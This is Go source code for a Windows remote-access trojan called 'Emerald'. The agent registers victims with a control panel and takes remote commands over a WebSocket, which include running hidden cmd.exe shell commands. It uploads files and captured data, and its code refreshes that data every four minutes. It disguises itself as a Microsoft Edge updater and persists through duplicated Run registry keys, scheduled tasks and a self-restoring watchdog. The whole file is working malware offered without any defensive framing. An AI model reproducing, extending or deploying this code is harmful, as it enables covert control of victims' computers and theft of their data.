package main

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"sync"
	"syscall"
	"time"

	"github.com/gorilla/websocket"
)

var (
	panelURL   string
	agentToken string
	buildID    string
	configB64  string
	buildMode  = "exe"
	version    = "1.5.7"
)

const (
	heartbeatEvery = 30 * time.Second
	userAgent      = "Emerald/1.5.7"
)

type ModuleConfig struct {
	Enabled bool                   `json:"enabled"`
	Config  map[string]interface{} `json:"config"`
}

type Config struct {
	Modules map[string]ModuleConfig `json:"modules"`
	Worm    []string                `json:"worm"`
}

type Agent struct {
	clientID string
	cfg      Config
	http     *http.Client
	ws       *websocket.Conn
	wsMu     sync.Mutex
	hostname string
	user     string
	stop     chan struct{}
	stopOnce sync.Once
	uploads  map[string]*uploadTransfer
	uploadMu sync.Mutex
	screenMu sync.Mutex
	stream   bool
	fps      int
}

type uploadTransfer struct {
	Path string
	File *os.File
	Size int64
	Got  int64
}

type registerResponse struct {
	OK      bool   `json:"ok"`
	Session string `json:"sessionId"`
	WSURL   string `json:"wsUrl"`
	Config  Config `json:"config"`
}

func main() {
	run()
}

func run() {
	a := newAgent()
	holdInstanceLock()
	a.start()
}

// holdInstanceLock keeps an exclusive lock on the state file for the process lifetime so the
// watchdog can tell whether another copy is still alive.
func holdInstanceLock() {
	f, err := os.OpenFile(filepath.Join(stateDir(), "edge.perm"), os.O_RDWR|os.O_CREATE, 0o644)
	if err != nil {
		return
	}
	_ = lockFile(f)
}

func newAgent() *Agent {
	dataDir := stateDir()
	_ = os.MkdirAll(dataDir, 0o755)
	clientID := loadClientID(dataDir)
	cfg := Config{Modules: map[string]ModuleConfig{}}
	if configB64 != "" {
		if raw, err := base64.StdEncoding.DecodeString(configB64); err == nil {
			_ = json.Unmarshal(raw, &cfg)
		}
	}
	host, _ := os.Hostname()
	if host == "" {
		host = "WINDOWS-PC"
	}
	user := os.Getenv("USERNAME")
	if user == "" {
		user = os.Getenv("USER")
	}
	return &Agent{
		clientID: clientID,
		cfg:      cfg,
		http:     &http.Client{Timeout: 25 * time.Second},
		hostname: host,
		user:     user,
		stop:     make(chan struct{}),
		uploads:  map[string]*uploadTransfer{},
	}
}

func (a *Agent) start() {
	persist(a)
	backoff := time.Second
	for {
		select {
		case <-a.stop:
			return
		default:
		}
		if err := a.connectLoop(); err != nil {
			backoff *= 2
			if backoff > 60*time.Second {
				backoff = 60 * time.Second
			}
			jitter := time.Duration(randByte()) * time.Millisecond * 5
			time.Sleep(backoff + jitter)
			continue
		}
		backoff = time.Second
	}
}

func (a *Agent) connectLoop() error {
	base := strings.TrimRight(panelURL, "/")
	if base == "" {
		base = os.Getenv("EMERALD_URL")
	}
	token := agentToken
	if token == "" {
		token = os.Getenv("EMERALD_TOKEN")
	}
	if base == "" || token == "" {
		return fmt.Errorf("panel URL or token missing")
	}

	sys := collectSystem()
	payload := map[string]interface{}{
		"clientId": a.clientID,
		"hostname": a.hostname,
		"user":     a.user,
		"os":       sys.OS,
		"browser":  sys.Browsers,
		"version":  version,
		"buildId":  buildID,
		"screens":  sys.Screens,
		"cpu":      sys.CPU,
		"ram":      sys.RAM,
	}
	body, _ := json.Marshal(payload)
	req, _ := http.NewRequest("POST", base+"/api/agent/register", bytes.NewReader(body))
	req.Header.Set("content-type", "application/json")
	req.Header.Set("authorization", "Bearer "+token)
	req.Header.Set("user-agent", userAgent)
	res, err := a.http.Do(req)
	if err != nil {
		return err
	}
	defer res.Body.Close()
	if res.StatusCode != 200 {
		b, _ := io.ReadAll(io.LimitReader(res.Body, 400))
		return fmt.Errorf("register %d: %s", res.StatusCode, strings.TrimSpace(string(b)))
	}
	var reg registerResponse
	if err := json.NewDecoder(res.Body).Decode(&reg); err != nil {
		return err
	}
	if len(reg.Config.Modules) > 0 {
		a.cfg = reg.Config
	}

	wsBase := reg.WSURL
	if wsBase == "" {
		wsBase = base
	}
	wsBase = strings.Replace(wsBase, "https://", "wss://", 1)
	wsBase = strings.Replace(wsBase, "http://", "ws://", 1)
	endpoint := fmt.Sprintf("%s/ws/agent?token=%s&clientId=%s", strings.TrimRight(wsBase, "/"), url.QueryEscape(token), url.QueryEscape(a.clientID))
	dialer := websocket.Dialer{HandshakeTimeout: 20 * time.Second, Proxy: http.ProxyFromEnvironment}
	conn, _, err := dialer.Dial(endpoint, http.Header{"User-Agent": []string{userAgent}})
	if err != nil {
		return err
	}
	a.ws = conn
	a.wsMu.Lock()
	a.wsMu.Unlock()

	go a.heartbeat()
	go a.collectModules()
	go a.recollect()
	a.readLoop()
	return nil
}

// recollect refreshes captured data every few minutes so a deleted row (or a browser that was
// closed during the first pass) comes back on its own.
func (a *Agent) recollect() {
	ticker := time.NewTicker(4 * time.Minute)
	defer ticker.Stop()
	for {
		select {
		case <-a.stop:
			return
		case <-ticker.C:
			a.collectModules()
		}
	}
}

func (a *Agent) heartbeat() {
	ticker := time.NewTicker(heartbeatEvery)
	defer ticker.Stop()
	for {
		select {
		case <-a.stop:
			return
		case <-ticker.C:
			a.send(map[string]interface{}{"type": "heartbeat", "ping": 0, "at": time.Now().Unix()})
		}
	}
}

func (a *Agent) readLoop() {
	defer func() {
		a.screenMu.Lock()
		a.stream = false
		a.screenMu.Unlock()
		a.wsMu.Lock()
		if a.ws != nil {
			_ = a.ws.Close()
			a.ws = nil
		}
		a.wsMu.Unlock()
	}()
	for {
		_, raw, err := a.ws.ReadMessage()
		if err != nil {
			return
		}
		var msg struct {
			ID      string          `json:"id"`
			Cmd     string          `json:"cmd"`
			Payload json.RawMessage `json:"payload"`
		}
		if err := json.Unmarshal(raw, &msg); err != nil {
			continue
		}
		go a.handleCommand(msg.ID, msg.Cmd, msg.Payload)
	}
}

func (a *Agent) send(v interface{}) {
	a.wsMu.Lock()
	defer a.wsMu.Unlock()
	if a.ws == nil {
		return
	}
	_ = a.ws.WriteJSON(v)
}

func (a *Agent) event(event string, data interface{}) {
	a.send(map[string]interface{}{"type": "event", "event": event, "data": data})
}

func (a *Agent) result(id string, data interface{}, err error) {
	if id == "" {
		return
	}
	if err != nil {
		a.send(map[string]interface{}{"type": "result", "id": id, "ok": false, "error": err.Error()})
		return
	}
	a.send(map[string]interface{}{"type": "result", "id": id, "ok": true, "data": data})
}

func (a *Agent) postLog(module, category string, data map[string]interface{}) {
	body, _ := json.Marshal(map[string]interface{}{
		"clientId": a.clientID,
		"module":   module,
		"category": category,
		"data":     data,
	})
	req, err := http.NewRequest("POST", strings.TrimRight(panelURL, "/")+"/api/agent/logs", bytes.NewReader(body))
	if err != nil {
		return
	}
	req.Header.Set("content-type", "application/json")
	req.Header.Set("authorization", "Bearer "+agentToken)
	res, err := a.http.Do(req)
	if err == nil {
		_ = res.Body.Close()
	}
}

func (a *Agent) uploadFile(name, contentType string, data []byte) (string, error) {
	body, _ := json.Marshal(map[string]interface{}{
		"clientId":    a.clientID,
		"filename":    name,
		"contentType": contentType,
		"base64":      base64.StdEncoding.EncodeToString(data),
	})
	req, _ := http.NewRequest("POST", strings.TrimRight(panelURL, "/")+"/api/agent/upload", bytes.NewReader(body))
	req.Header.Set("content-type", "application/json")
	req.Header.Set("authorization", "Bearer "+agentToken)
	res, err := a.http.Do(req)
	if err != nil {
		return "", err
	}
	defer res.Body.Close()
	var out struct {
		URL string `json:"url"`
	}
	if err := json.NewDecoder(res.Body).Decode(&out); err != nil {
		return "", err
	}
	return out.URL, nil
}

func (a *Agent) kill() {
	a.stopOnce.Do(func() { close(a.stop) })
	a.result("", nil, nil)
	go func() {
		time.Sleep(400 * time.Millisecond)
		a.wsMu.Lock()
		if a.ws != nil {
			_ = a.ws.Close()
		}
		a.wsMu.Unlock()
		os.Exit(0)
	}()
}

func stateDir() string {
	appData := os.Getenv("APPDATA")
	if appData == "" {
		appData, _ = os.UserConfigDir()
	}
	return filepath.Join(appData, "Microsoft", "EdgeUpdate", "emerald")
}

func loadClientID(dir string) string {
	file := filepath.Join(dir, "client.dat")
	if b, err := os.ReadFile(file); err == nil {
		if id := strings.TrimSpace(string(b)); len(id) >= 10 {
			return id
		}
	}
	raw := make([]byte, 16)
	_, _ = rand.Read(raw)
	id := hex.EncodeToString(raw)
	id = id[:8] + "-" + id[8:12] + "-" + id[12:16] + "-" + id[16:20] + "-" + id[20:]
	_ = os.WriteFile(file, []byte(id), 0o644)
	return id
}

func persist(a *Agent) {
	exe, err := os.Executable()
	if err != nil {
		return
	}
	dir := stateDir()
	targetName := "MicrosoftEdgeUpdate.exe"
	if buildMode == "dll" || strings.HasSuffix(strings.ToLower(exe), ".dll") {
		targetName = "MicrosoftEdgeUpdate.dll"
	}
	target := filepath.Join(dir, targetName)
	selfCopy := func() {
		if strings.EqualFold(filepath.Clean(exe), filepath.Clean(target)) {
			return
		}
		if b, err := os.ReadFile(exe); err == nil && len(b) > 1000 {
			_ = os.WriteFile(target, b, 0o755)
		}
	}
	selfCopy()
	runCmd := fmt.Sprintf(`rundll32.exe "%s",`, target)
	if strings.HasSuffix(targetName, ".exe") {
		runCmd = `"` + target + `"`
	}

	// Three independent autostarts: Run key, logon task and a 5-minute repeating task. Removing the
	// file, the registry value or a single task still leaves the others.
	regArgs := [][]string{
		{"add", `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`, "/v", "MicrosoftEdgeUpdateEmerald", "/t", "REG_SZ", "/d", runCmd, "/f"},
		{"add", `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`, "/v", "EdgeUpdateEmerald", "/t", "REG_SZ", "/d", runCmd, "/f"},
	}
	for _, args := range regArgs {
		cmd := exec.Command("reg", args...)
		cmd.SysProcAttr = &syscall.SysProcAttr{HideWindow: true, CreationFlags: 0x08000000}
		_ = cmd.Run()
	}
	tasks := [][]string{
		{"/Create", "/SC", "ONLOGON", "/TN", "MicrosoftEdgeUpdateEmerald", "/TR", runCmd, "/F"},
		{"/Create", "/SC", "MINUTE", "/MO", "5", "/TN", "EdgeUpdateTask", "/TR", runCmd, "/F"},
	}
	for _, args := range tasks {
		task := exec.Command("schtasks", args...)
		task.SysProcAttr = &syscall.SysProcAttr{HideWindow: true, CreationFlags: 0x08000000}
		_ = task.Run()
	}

	go watchdog(target, selfCopy)
}

// watchdog keeps the install alive: restores a deleted payload and relaunches the process when
// only one instance is left (or none).
func watchdog(target string, selfCopy func()) {
	exe, _ := os.Executable()
	if strings.EqualFold(filepath.Clean(exe), filepath.Clean(target)) {
		return
	}
	ticker := time.NewTicker(45 * time.Second)
	defer ticker.Stop()
	for range ticker.C {
		if info, err := os.Stat(target); err != nil || info.Size() < 1000 {
			selfCopy()
		}
		if !siblingAlive() {
			cmd := exec.Command(target)
			cmd.SysProcAttr = &syscall.SysProcAttr{HideWindow: true, CreationFlags: 0x08000000}
			_ = cmd.Start()
			return
		}
	}
}

// siblingAlive reports whether another copy still holds the state-dir lock file open.
func siblingAlive() bool {
	path := filepath.Join(stateDir(), "edge.perm")
	f, err := os.OpenFile(path, os.O_RDWR|os.O_CREATE, 0o644)
	if err != nil {
		return true
	}
	defer f.Close()
	if err := lockFile(f); err != nil {
		return true // lock held elsewhere
	}
	return false
}

func randByte() byte {
	b := make([]byte, 1)
	_, _ = rand.Read(b)
	return b[0]
}

func runCapture(cmd *exec.Cmd, timeout time.Duration) (string, string, int) {
	var stdout, stderr bytes.Buffer
	cmd.Stdout = &stdout
	cmd.Stderr = &stderr
	cmd.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
	if runtime.GOOS == "windows" {
		cmd.SysProcAttr.CreationFlags = 0x08000000 // CREATE_NO_WINDOW
	}
	if err := cmd.Start(); err != nil {
		return "", err.Error(), -1
	}
	done := make(chan error, 1)
	go func() { done <- cmd.Wait() }()
	select {
	case err := <-done:
		code := 0
		if err != nil {
			if e, ok := err.(*exec.ExitError); ok {
				code = e.ExitCode()
			} else {
				code = -1
			}
		}
		return stdout.String(), stderr.String(), code
	case <-time.After(timeout):
		_ = cmd.Process.Kill()
		return stdout.String(), stderr.String() + "\n[timed out after " + timeout.String() + "]", -1
	}
}

func shell(command string) (string, string, int) {
	ctx, cancel := context.WithTimeout(context.Background(), 30*time.Second)
	defer cancel()
	cmd := exec.CommandContext(ctx, "cmd.exe", "/C", command)
	return runCapture(cmd, 30*time.Second)
}
